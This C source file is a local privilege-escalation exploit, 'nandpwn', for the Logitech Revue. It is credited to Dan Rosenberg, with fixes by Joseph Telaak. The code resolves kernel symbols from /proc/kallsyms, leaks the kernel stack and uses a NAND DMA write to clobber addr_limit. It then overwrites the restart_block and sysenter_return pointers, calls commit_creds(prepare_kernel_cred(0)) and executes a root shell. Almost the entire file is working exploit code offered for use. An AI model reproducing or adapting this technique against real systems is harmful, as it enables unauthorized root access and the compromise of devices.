/*
 * nandpwn
 * Logitech Revue local root exploit
 *
 * Dan Rosenberg (dan.j.rosenberg@gmail.com)
 *
 * Fixed by Joseph Telaak:
 *  - Clear only stale/disabled IRQ bits before DMA (originals blocked DMA_DONE)
 *  - Poll for DMA_DONE instead of a fixed spin loop
 *  - All post-DMA syscalls via int 0x80 (DMA corrupts sysenter_return)
 *  - Warm page cache before exploit (mlockall fails on Android's RLIMIT_MEMLOCK)
 *  - Read vdso from /proc/self/auxv instead of parsing /proc/self/maps
 *  - Target a known-erased NAND page (single DMA only; repeated access crashes)
 */

#define _GNU_SOURCE

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <limits.h>
#include <errno.h>
#include <syscall.h>
#include <sys/mman.h>

/* Offset from base of thread_info to addr_limit variable */
#define LIMIT_OFFSET 24

/* Offset from base of thread_info to restart_block fptr */
#define RESTART_OFFSET 28

/* Logitech Revue is 50/50 user/kernel */
#define PAGE_OFFSET 0x80000000

/* Offset in vdso to sysenter return address */
#define VDSO_OFFSET 0x424

/*
 * NAND page whose first 4 bytes are >= 0x80000000.  An erased page
 * (all 0xFF) is ideal: addr_limit becomes 0xFFFFFFFF.
 *
 * Find candidates with scan-test (in this repo) and set the value here.
 * The page must be stable across reboots (erased pages are, since NAND
 * reads don't modify flash).
 */
#define TARGET_PAGE 0x268c

typedef int __attribute__((regparm(3))) (* _commit_creds)(unsigned long cred);
typedef unsigned long __attribute__((regparm(3))) (* _prepare_kernel_cred)(unsigned long cred);
_commit_creds commit_creds;
_prepare_kernel_cred prepare_kernel_cred;

int fds[2];

/* Forward declarations */
int fake_sys(int sys, int arg1, int arg2, int arg3);
int clobber(unsigned long addr, unsigned int pageno);
int setup(void);
unsigned long get_kstack(void);

/* simple payload */
static int __attribute__((regparm(3))) getroot()
{

	commit_creds(prepare_kernel_cred(0));
	return 0;
}

unsigned long get_kernel_addr(char *name)
{

	FILE *f;
	unsigned long addr;
	char dummy;
	char sname[512];
	int ret;

	f = fopen("/proc/kallsyms", "r");
	if (f == NULL)
		return 0;

	ret = 0;
	while(ret != EOF) {
		ret = fscanf(f, "%p %c %s\n", (void **)&addr, &dummy, sname);
		if (!strcmp(name, sname)) {
			printf("[+] %s resolved to %p\n", name, (void *)addr);
			fclose(f);
			return addr;
		}
	}

	fclose(f);
	return 0;
}

/* We need to use int 0x80 instead of sysenter because we've
 * clobbered the sysenter_return function pointer */
int fake_sys(int sys, int arg1, int arg2, int arg3)
{

	int ret;

        asm(    "movl %1, %%eax;\n"
                "movl %2, %%ebx;\n"
                "movl %3, %%ecx;\n"
                "movl %4, %%edx;\n"
                "int $0x80;\n"
                "movl %%eax, %0;\n"
                : "=r"(ret)
                : "m"(sys), "m"(arg1), "m"(arg2), "m"(arg3)
                : "eax", "ebx", "ecx", "edx");

        return ret;

}

static void safe_write(const char *s, int len)
{
	fake_sys(__NR_write, 1, (int)s, len);
}

int getprivs(unsigned long kstack, unsigned long vdso)
{

	int ret;
	unsigned long target = kstack + RESTART_OFFSET;
	unsigned long vals[9];

	memset(vals, 0, sizeof(vals));

	vals[0] = (unsigned long)&getroot;
	vals[8] = vdso;

	/* Overwrite restart_block and sysenter_return function
	 * pointers */
	int wret, rret;
	wret = fake_sys(__NR_write, fds[1], (int)&vals, 36);
	rret = fake_sys(__NR_read, fds[0], (int)target, 36);

	if (rret != 36) {
		safe_write("[-] pipe read failed\n", 21);
		return -1;
	}

	safe_write("[+] restart_block overwritten\n", 30);

	fake_sys(__NR_restart_syscall, 0, 0, 0);

	safe_write("[*] survived restart\n", 21);

	return 0;

}

static void warm_page_cache(void)
{
	int fd = open("/proc/self/exe", O_RDONLY);
	if (fd >= 0) {
		char waste[4096];
		while (read(fd, waste, 4096) > 0) {}
		close(fd);
	}
}

static unsigned long resolve_vdso(void)
{
	int fd;
	unsigned long auxv[2];
	unsigned long base = 0;

	fd = open("/proc/self/auxv", O_RDONLY);
	if (fd < 0)
		return 0;

	while (read(fd, auxv, 8) == 8) {
		if (auxv[0] == 33) { /* AT_SYSINFO_EHDR */
			base = auxv[1];
			break;
		}
		if (auxv[0] == 32) /* AT_SYSINFO (fallback) */
			base = auxv[1] & ~0xFFF;
		if (auxv[0] == 0)
			break;
	}
	close(fd);
	return base;
}

int main(int argc, char * argv[])
{

	int ret;
	unsigned long phys, kstack, vdso;

	/*
	 * On the Revue, mlockall fails (RLIMIT_MEMLOCK ~64 KB, binary
	 * ~1 MB).  Instead, read our own binary to populate the page
	 * cache so no code page faults hit the NAND during the exploit.
	 * Re-warm after the settle delay in case the kernel evicted
	 * pages under memory pressure.
	 */
	mlockall(MCL_CURRENT | MCL_FUTURE);
	warm_page_cache();

	printf("[*] Waiting for NAND settle...\n");
	fflush(stdout);
	sleep(20);

	warm_page_cache();

	/* Resolve kernel symbols */
	commit_creds = (_commit_creds)get_kernel_addr("commit_creds");
	prepare_kernel_cred = (_prepare_kernel_cred)get_kernel_addr("prepare_kernel_cred");

	vdso = resolve_vdso();
	if (!vdso) {
		printf("[-] Failed to resolve vdso.\n");
		return -1;
	}

	printf("[*] Resolved vdso to %lx\n", vdso);
	fflush(stdout);

	vdso += VDSO_OFFSET;

	/* Setup for our leak */
	ret = setup();

	if(ret < 0) {
		printf("[*] Setup for kstack leak failed.\n");
		return -1;
	}

	/* Get our kernel stack base address using libkstack */
	kstack = get_kstack();
	printf("[*] Kernel stack found at: %lx\n", kstack);
	fflush(stdout);

	phys = kstack - PAGE_OFFSET + LIMIT_OFFSET;

	printf("[*] Clobbering physical address %lx\n", phys);
	fflush(stdout);

	/* Allocate pipe BEFORE clobber (libc functions use SYSENTER
	 * which dies after clobber corrupts sysenter_return) */
	pipe(fds);

	clobber(phys, TARGET_PAGE);

	/* ALL output and syscalls from here use int 0x80 only */

	ret = getprivs(kstack, vdso);

	int uid = fake_sys(__NR_getuid32, 0, 0, 0);

	if (uid == 0) {
		safe_write("[+] Got root!\n", 14);

		struct { long sec; long nsec; } ts = { 2, 0 };
		fake_sys(__NR_nanosleep, (int)&ts, 0, 0);

		/*
		 * If argv[1] was given, run it via sh -c so the caller
		 * can pass a command without stdin (musl's CRT opens
		 * /dev/null on fd 0 when adb closes it before exec).
		 */
		{
			char *sh = "/system/bin/sh";
			char *argvp[4];
			char *envp[] = { (char *)0 };
			if (argc > 1) {
				argvp[0] = sh;
				argvp[1] = "-c";
				argvp[2] = argv[1];
				argvp[3] = (char *)0;
			} else {
				argvp[0] = sh;
				argvp[1] = (char *)0;
			}
			fake_sys(__NR_execve, (int)sh, (int)argvp, (int)envp);
		}

		safe_write("[-] Failed to spawn shell\n", 26);
	}

	safe_write("[-] Failed to get root.\n", 24);
	fake_sys(__NR_exit, 1, 0, 0);

	return 1;
}
